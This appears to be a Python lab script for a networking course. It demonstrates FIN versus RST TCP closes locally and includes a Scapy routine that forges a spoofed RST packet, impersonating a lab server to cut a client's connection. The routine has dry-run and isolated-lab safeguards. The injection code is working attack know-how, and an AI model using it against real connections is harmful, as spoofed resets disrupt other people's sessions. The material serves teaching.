"""Compare FIN/RST TCP termination and simulate a TCP RST injection
in an isolated three-machine laboratory.
"""

import argparse
import socket
import struct
import sys
from enum import Enum


HOST = "127.0.0.1"
TIMEOUT = 3.0
PING = b"PING\n"
ACK = b"ACK\n"

# Addresses defined by the TP. Keep this allowlist restrictive.
CLIENT_IP = "10.10.0.10"
SERVER_IP = "10.10.0.20"
ATTACKER_IP = "10.10.0.30"
SERVER_PORT = 9000


class CloseMode(Enum):
    FIN = "fin"
    RST = "rst"


def expect_line(
    connection: socket.socket,
    expected: bytes,
) -> None:
    # TCP is a byte stream; newline acts as a message delimiter.
    with connection.makefile("rb") as reader:
        received = reader.readline()

    if received != expected:
        raise RuntimeError(
            f"Expected {expected!r}, received {received!r}"
        )


def exchange_messages(
    client: socket.socket,
    server: socket.socket,
) -> None:
    client.sendall(PING)
    expect_line(server, PING)

    server.sendall(ACK)
    expect_line(client, ACK)


def prepare_close(
    server: socket.socket,
    mode: CloseMode,
) -> None:
    if mode is CloseMode.FIN:
        # Half-close: send FIN while keeping the receiving direction open.
        server.shutdown(socket.SHUT_WR)

    elif mode is CloseMode.RST:
        # Abortive close (RST) via SO_LINGER with zero timeout.
        server.setsockopt(
            socket.SOL_SOCKET,
            socket.SO_LINGER,
            struct.pack("ii", 1, 0),
        )

    else:
        raise ValueError(f"Unsupported close mode: {mode!r}")


def observe_peer_close(
    client: socket.socket,
) -> CloseMode:
    try:
        received = client.recv(1)

    except ConnectionResetError:
        return CloseMode.RST

    # An empty byte string indicates an orderly shutdown (EOF).
    if received == b"":
        return CloseMode.FIN

    raise RuntimeError(
        f"Unexpected data after exchange: {received!r}"
    )


def run_experiment(mode: CloseMode) -> CloseMode:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as listener:
        listener.settimeout(TIMEOUT)

        # Port 0 lets the OS allocate an available ephemeral port.
        listener.bind((HOST, 0))
        listener.listen(1)

        with socket.create_connection(
            listener.getsockname(),
            timeout=TIMEOUT,
        ) as client:
            server, _ = listener.accept()

            with server:
                server.settimeout(TIMEOUT)
                exchange_messages(client, server)
                prepare_close(server, mode)

            # Abortive termination takes effect when the server socket closes.
            return observe_peer_close(client)


def run_local_experiments(mode: str) -> None:
    modes = (
        tuple(CloseMode)
        if mode == "both"
        else (CloseMode(mode),)
    )

    if CloseMode.RST in modes and not sys.platform.startswith("linux"):
        print(
            "Note: RST-close behaviour via SO_LINGER may differ on "
            f"{sys.platform}; observing results anyway."
        )

    for expected in modes:
        observed = run_experiment(expected)

        if observed is not expected:
            raise RuntimeError(
                f"Expected {expected.name}, observed {observed.name}"
            )

        description = (
            "end of stream"
            if observed is CloseMode.FIN
            else "connection reset"
        )

        print(f"{observed.name}: {description}")


# ---------------------------------------------------------------------
# TP injection: forged RST packet using Scapy
# ---------------------------------------------------------------------

def validate_injection_arguments(
    client_port: int,
    sequence: int,
) -> None:
    if not 1 <= client_port <= 65535:
        raise ValueError("The client port must be between 1 and 65535.")

    if not 0 <= sequence <= 0xFFFFFFFF:
        raise ValueError("The TCP sequence number must be a 32-bit value.")


def build_rst_packet(
    client_port: int,
    sequence: int,
    sequence_mode: str,
):
    """Build one RST packet imitating the server defined by the TP."""

    try:
        from scapy.layers.inet import IP, TCP
    except ImportError as exc:
        raise RuntimeError(
            "Scapy is required for injection. Install it with: "
            "python3 -m pip install scapy"
        ) from exc

    validate_injection_arguments(client_port, sequence)

    if sequence_mode == "wrong":
        # Deliberately alter the observed sequence number for comparison.
        sequence = (sequence + 1) & 0xFFFFFFFF

    return (
        IP(src=SERVER_IP, dst=CLIENT_IP)
        / TCP(
            sport=SERVER_PORT,
            dport=client_port,
            flags="R",
            seq=sequence,
        )
    )


def _interface_ip(interface: str) -> str:
    """Resolve an interface name to its IPv4 address on any platform."""

    from scapy.all import conf

    iface = conf.ifaces.dev_from_name(interface)
    if iface is None:
        raise RuntimeError(f"Unknown interface: {interface!r}")
    return iface.ip or ""


def run_injection(
    client_port: int,
    sequence: int,
    sequence_mode: str,
    interface: str,
    send_packet: bool,
    confirm_isolated_lab: bool,
) -> None:
    if sys.platform.startswith("win"):
        print(
            "Windows detected: Scapy requires Npcap (https://npcap.com) "
            "and an elevated shell for raw-socket sends."
        )

    if send_packet and not confirm_isolated_lab:
        raise RuntimeError(
            "Sending requires --confirm-isolated-lab."
        )

    try:
        from scapy.layers.inet import TCP
        from scapy.sendrecv import send
    except ImportError as exc:
        raise RuntimeError(
            "Scapy is required. Install it with: "
            "python3 -m pip install scapy"
        ) from exc

    interface_ip = _interface_ip(interface)

    if interface_ip != ATTACKER_IP:
        raise RuntimeError(
            f"Interface {interface!r} has address {interface_ip!r}; "
            f"expected {ATTACKER_IP}."
        )

    packet = build_rst_packet(
        client_port,
        sequence,
        sequence_mode,
    )

    print("\n--- TCP RST packet ---")
    print(f"Source      : {SERVER_IP}:{SERVER_PORT} (impersonated)")
    print(f"Destination : {CLIENT_IP}:{client_port}")
    print(f"Sequence    : {packet[TCP].seq}")
    print(f"Mode        : {sequence_mode}")
    print(f"Interface   : {interface}")
    print(packet.summary())

    if not send_packet:
        print("\nDry run complete. Nothing was transmitted.")
        return

    print("\nSending one RST packet in the isolated lab...")
    send(packet, iface=interface, count=1, verbose=False)
    print("Packet transmission requested.")
    print(
        "Important: transmission does not prove that the client "
        "accepted the RST. Verify the connection and Wireshark capture."
    )


# ---------------------------------------------------------------------
# Command-line interface
# ---------------------------------------------------------------------

def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)

    parser.add_argument(
        "--mode",
        choices=("fin", "rst", "both", "inject"),
        default="both",
        help="FIN/RST local demonstration or TP injection mode.",
    )

    # Parameters used only with --mode inject.
    parser.add_argument(
        "--client-port",
        type=int,
        help="Ephemeral TCP port of client A, observed in Wireshark.",
    )

    parser.add_argument(
        "--seq",
        type=int,
        help="Absolute ACK number observed in an A-to-B packet.",
    )

    parser.add_argument(
        "--sequence-mode",
        choices=("expected", "wrong"),
        default="expected",
        help="Use the observed sequence or an intentionally incorrect one.",
    )

    parser.add_argument(
        "--iface",
        help="Network interface on machine M (10.10.0.30).",
    )

    parser.add_argument(
        "--send",
        action="store_true",
        help="Actually transmit the RST packet; otherwise perform a dry run.",
    )

    parser.add_argument(
        "--confirm-isolated-lab",
        action="store_true",
        help="Confirm that the three machines are on an isolated lab network.",
    )

    args = parser.parse_args()

    if args.mode != "inject" and (
        args.send
        or args.client_port is not None
        or args.seq is not None
        or args.iface is not None
    ):
        parser.error(
            "--client-port/--seq/--iface/--send require --mode inject"
        )

    if args.mode == "inject":
        missing = [
            name
            for name, value in (
                ("--client-port", args.client_port),
                ("--seq", args.seq),
                ("--iface", args.iface),
            )
            if value is None
        ]

        if missing:
            parser.error(
                "Injection mode requires: " + ", ".join(missing)
            )

        try:
            run_injection(
                client_port=args.client_port,
                sequence=args.seq,
                sequence_mode=args.sequence_mode,
                interface=args.iface,
                send_packet=args.send,
                confirm_isolated_lab=args.confirm_isolated_lab,
            )
        except (RuntimeError, ValueError) as exc:
            parser.error(str(exc))

    else:
        run_local_experiments(args.mode)


if __name__ == "__main__":
    main()